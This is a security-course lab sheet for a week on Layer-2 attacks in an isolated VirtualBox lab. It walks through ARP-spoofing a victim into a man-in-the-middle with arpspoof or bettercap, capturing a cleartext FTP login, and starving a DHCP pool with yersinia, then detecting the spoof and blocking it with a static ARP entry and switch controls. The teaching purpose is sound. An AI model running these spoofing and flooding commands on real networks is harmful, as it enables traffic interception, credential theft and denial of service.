# Week 14 · Layer-2 & LAN attacks — Lab

> [!IMPORTANT]
> **Start clean, even if you jumped straight to this week.**
> **You need:** The VM lab, all VMs restored to the clean snapshot (no old ARP entries or static entries).
> From the repo folder, list leftovers from any week, then remove them:
> ```bash
> bash tools/lab-reset.sh          # lists only
> bash tools/lab-reset.sh --yes    # removes what was listed
> ```
> **VMs:** in VirtualBox, restore each VM's clean snapshot (this discards changes made since the snapshot).

> 🚪 **Start here:** open [`visual-lesson.html`](visual-lesson.html) in a browser, or in VS Code with Microsoft's **Live Preview**. GitHub shows HTML as source, so use the animations below there. Every command with its flags: [`06-commands.md`](06-commands.md).

> Time: ~60–75 min. **⚠ RULES OF ENGAGEMENT — read first.** Every attack here redirects or floods traffic. Run it **only** on your isolated host-only lab (`192.168.56.0/24`), with **all three VMs** powered on. ARP/DHCP attacks on any network you don't own are illegal and disruptive. Snapshot the VMs first.

This is the first week that needs the **whole lab on the shared wire**: Kali `.10` (attacker), Metasploitable `.20`, Ubuntu `.30` (victim). The host-only network *is* your Layer-2 segment.

Banner convention:

```
▶ Kali 192.168.56.10  ⇒  victim/target     # who attacks whom
▶ on VICTIM .30                              # run on the victim to observe the effect
```

---

## Contents

- [Goal & environment](#goal--environment)
- [Part A — See it: the ARP cache you're about to poison](#part-a--see-it-the-arp-cache-youre-about-to-poison)
- [Part B — Do it: ARP spoof into a man-in-the-middle](#part-b--do-it-arp-spoof-into-a-man-in-the-middle)
- [Part C — Chain it: DHCP attacks + detect the spoof](#part-c--chain-it-dhcp-attacks--detect-the-spoof)
- [Part D — Detect & fix: add the missing authentication](#part-d--detect--fix-add-the-missing-authentication)
- [Cleanup](#cleanup)

---

## Goal & environment

**Goal:** become the man-in-the-middle between two lab hosts with ARP spoofing, watch their cleartext traffic flow through you, exhaust a DHCP pool — then *detect* the attack and *defeat* it with a static ARP entry.

- **All three VMs on**, host-only, static IPs from `LEVEL-2-LAB-SETUP.md`.
- **Kali tools** (pre-installed): `arpspoof`/`dsniff`, `ettercap`, `bettercap`, `yersinia`, `tcpdump`, `scapy`.
- **Snapshots taken:** yes — ARP poisoning can disrupt lab connectivity; rollback is your reset.

---

## Part A — See it: the ARP cache you're about to poison

First, understand the target: every host keeps an **ARP cache** mapping IPs to MACs. Look at the victim's:

```
▶ on VICTIM .30
ip neigh                       # the ARP cache: each IP and the MAC it trusts
```

**What you should see:** the gateway `192.168.56.1` (and Kali `.10`) each listed with their **real** MAC. Note the gateway's MAC — in Part B you'll watch it change to Kali's.

Now *see the lie* before you send it. On Kali, build the forged ARP reply (this only prints it — it sends nothing):

```
▶ Kali 192.168.56.10
python3 demo/craft_arp.py
```

**Verified output (the forged ARP reply):**

```
###[ ARP ]###
   op        = is-at
   hwsrc     = 08:00:27:de:ad:be      <- the ATTACKER's MAC
   psrc      = 192.168.56.1           <- claiming to be the GATEWAY
   hwdst     = 08:00:27:00:00:30
   pdst      = 192.168.56.30          <- sent to the VICTIM
```

That's the entire attack in one packet: *"the gateway (`.1`) is at my MAC."* Unsolicited, unauthenticated, and the victim will believe it.

---

## Part B — Do it: ARP spoof into a man-in-the-middle

### B1 · Turn on forwarding (so the victim stays online)

If you intercept traffic but don't pass it on, the victim loses connectivity and notices. Enable IP forwarding so Kali **relays** what it intercepts — a silent MITM:

```
▶ Kali 192.168.56.10
cat /proc/sys/net/ipv4/ip_forward                       # BEFORE: 0 (off)
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward         # AFTER: 1 (relay on)
```

### B2 · Poison both directions

Tell the victim "I'm the gateway" **and** the gateway "I'm the victim" — now you sit between them:

```
▶ Kali 192.168.56.10  ⇒  victim .30  (two shells, leave both running)
sudo arpspoof -i eth1 -t 192.168.56.30 192.168.56.1     # tell .30 that .1 is at Kali's MAC
sudo arpspoof -i eth1 -t 192.168.56.1  192.168.56.30     # tell .1 that .30 is at Kali's MAC
```

*(Prefer one tool? `sudo bettercap -iface eth1` then `set arp.spoof.targets 192.168.56.30; arp.spoof on` does both directions.)*

### B3 · Prove you're in the middle — before/after

```
▶ on VICTIM .30
ip neigh show 192.168.56.1            # BEFORE poisoning: gateway = its REAL mac
# ... while arpspoof runs ...
ip neigh show 192.168.56.1            # AFTER: gateway = 08:00:27:de:ad:be  (KALI's mac!)
```

**The tell:** the gateway IP now resolves to **Kali's MAC**. The victim's traffic to the gateway is physically going to Kali first. You changed nothing on the victim — you just lied to it.

### B4 · Read what flows through you (ties to Week 13)

> [!IMPORTANT]
> **Spoof the right pair.** `.20` is on the same network as the victim, so victim → `.20` traffic never goes to the gateway. The B2 pair (`.30` ↔ `.1`) will **not** show this FTP login. Stop it, then spoof `.30` ↔ `.20`:
>
> ```bash
> sudo arpspoof -i eth1 -t 192.168.56.30 192.168.56.20     # shell 1
> sudo arpspoof -i eth1 -t 192.168.56.20 192.168.56.30     # shell 2
> ```

With the MITM up, capture on Kali while the victim uses a **cleartext** service:

```
▶ Kali 192.168.56.10
sudo tcpdump -i eth1 'tcp port 21 or tcp port 80' -w mitm.pcap
```
```
▶ on VICTIM .30   (generate victim traffic)
ftp 192.168.56.20        # log in to Metasploitable's FTP (cleartext USER/PASS)
```

Open `mitm.pcap` in Wireshark and **Follow TCP Stream**: the victim's `USER`/`PASS` are right there — **you captured another host's credentials without touching that host.** That's ARP spoofing + Week 13's cleartext lesson combined: the reason encryption and segmentation are not optional.

---

## Part C — Chain it: DHCP attacks + detect the spoof

### C1 · Stand up a DHCP server to attack (on the Ubuntu target)

The host-only net has no DHCP (you set static IPs), so give yourself a small pool to attack:

```
▶ on .30   (the "DHCP server" for this exercise)
sudo apt-get install -y isc-dhcp-server
sudo tee /etc/dhcp/dhcpd.conf >/dev/null <<'EOF'
subnet 192.168.56.0 netmask 255.255.255.0 {
  range 192.168.56.100 192.168.56.110;     # a deliberately TINY pool (11 leases)
  option routers 192.168.56.1;
}
EOF
sudo systemctl restart isc-dhcp-server
```

### C2 · DHCP starvation — exhaust the pool

```
▶ Kali 192.168.56.10  ⇒  the DHCP pool
sudo yersinia -I            # interactive: choose DHCP -> "sending DISCOVER packet" (flood)
# or a quick scapy flood of DISCOVERs, each with a fresh MAC (see demo/craft_arp.py for the packet)
```
```
▶ on .30
sudo dhcp-lease-list        # watch the 11 leases get consumed by fake MACs -> pool EXHAUSTED
```

**What you should see:** the tiny pool fills with bogus MACs in seconds; a real host now gets **no IP** — a Layer-2 denial of service. (A **rogue DHCP** server is the other half: answer faster than the real one and hand victims *your* box as their gateway/DNS — MITM at join time, no ARP needed.)

### C3 · Detect the ARP spoof (the defender flips on)

While Part B is running, capture ARP and run the detector:

```
▶ Kali (or the victim) 
sudo tcpdump -i eth1 arp -w arp.pcap          # capture ~10s of ARP during the attack
python3 demo/arp_monitor.py arp.pcap          # or analyse the provided sample:
python3 demo/arp_monitor.py demo/samples/arp-spoof.pcap
```

**Verified output (against the sample):**

```
  learn   192.168.56.1    is-at 0a:00:27:00:00:01
  learn   192.168.56.30   is-at 08:00:27:00:00:30
  ALERT   192.168.56.1    now claims 08:00:27:de:ad:be  (was 0a:00:27:00:00:01) -- ARP SPOOFING
  ALERT   192.168.56.30   now claims 08:00:27:de:ad:be  (was 08:00:27:00:00:30) -- ARP SPOOFING
  ...
=== summary ===
  bindings learned : 3
  spoof alerts     : 30
  FLOOD   192.168.56.1 sent 16 is-at replies (gratuitous-ARP flood -- typical of an active poisoner)
```

The signature is unmistakable: **one IP suddenly claims a second MAC**, and a **flood** of unsolicited replies. This is the host-side version of what a switch's **Dynamic ARP Inspection** does automatically.

---

## Part D — Detect & fix: add the missing authentication

![DHCP's DORA exchange and where the attacks hit it](img/dhcp-dora-attacks.svg)

Every fix adds the authentication the protocol lacked. **Prove one yourself:**

### D1 · Static ARP entry defeats the spoof (host-side, provable)

```
▶ on VICTIM .30
ip neigh show 192.168.56.1                              # (being poisoned -> shows Kali's MAC)
sudo ip neigh replace 192.168.56.1 lladdr 0a:00:27:00:00:01 dev enp0s8 nud permanent
#                                   ^ the gateway's REAL MAC, pinned
ip neigh show 192.168.56.1                              # now PERMANENT -> arpspoof can't move it
```

**Before:** the forged reply moved the gateway to Kali's MAC. **After:** a `permanent` entry ignores ARP replies for that IP — the spoof bounces off. (Static ARP doesn't scale to a big network, which is exactly why switches do it centrally with DAI.)

### D2 · The switch controls (where you'd really fix it)

![L2 defenses mapped to the attacks](img/l2-defenses.svg)

On managed switches — the gear you've worked on — each attack has a matching control:

- **DHCP snooping** → trust DHCP Offers only from the real uplink port; kills **rogue DHCP** and builds the IP↔MAC binding table.
- **Dynamic ARP Inspection (DAI)** → drop ARP replies that disagree with the snooping binding table; kills **ARP spoofing** fleet-wide.
- **Port security** → limit/pin MACs per port; kills **MAC flooding** and **DHCP starvation** (caps fake MACs).
- **802.1X** → authenticate the *device* before the port passes any data; stops the rogue laptop ever reaching Layer 2.
- **Segmentation (VLANs, Week 15)** → shrink the blast radius so one poisoned segment isn't the whole network.

### D3 · Detect when you don't own the switch

Host/sensor-side, keep `arp_monitor.py` (or `arpwatch`) running and ship its alerts to the SIEM (Level 3). A duplicate IP↔MAC binding is a high-fidelity, low-false-positive signal — a great standing detection.

---

## Cleanup

```bash
# 1. stop the attacks: Ctrl-C the arpspoof/yersinia shells (arpspoof re-ARPs the real MACs as it exits)
# 2. turn off forwarding on Kali:
echo 0 | sudo tee /proc/sys/net/ipv4/ip_forward
# 3. clear a poisoned cache on the victim if needed:
sudo ip neigh flush all
# 4. stop the lab DHCP server on .30:   sudo systemctl stop isc-dhcp-server
# if anything feels stuck, restore the VM snapshots.
```

**You've done it** when you can: read a victim's ARP cache, poison it into a MITM, capture its cleartext login *through* Kali, exhaust a DHCP pool, **detect** the spoof with `arp_monitor.py`, and **defeat** it with a static ARP entry — then name the switch control (DAI / DHCP snooping / port security / 802.1X) that fixes each attack at scale.
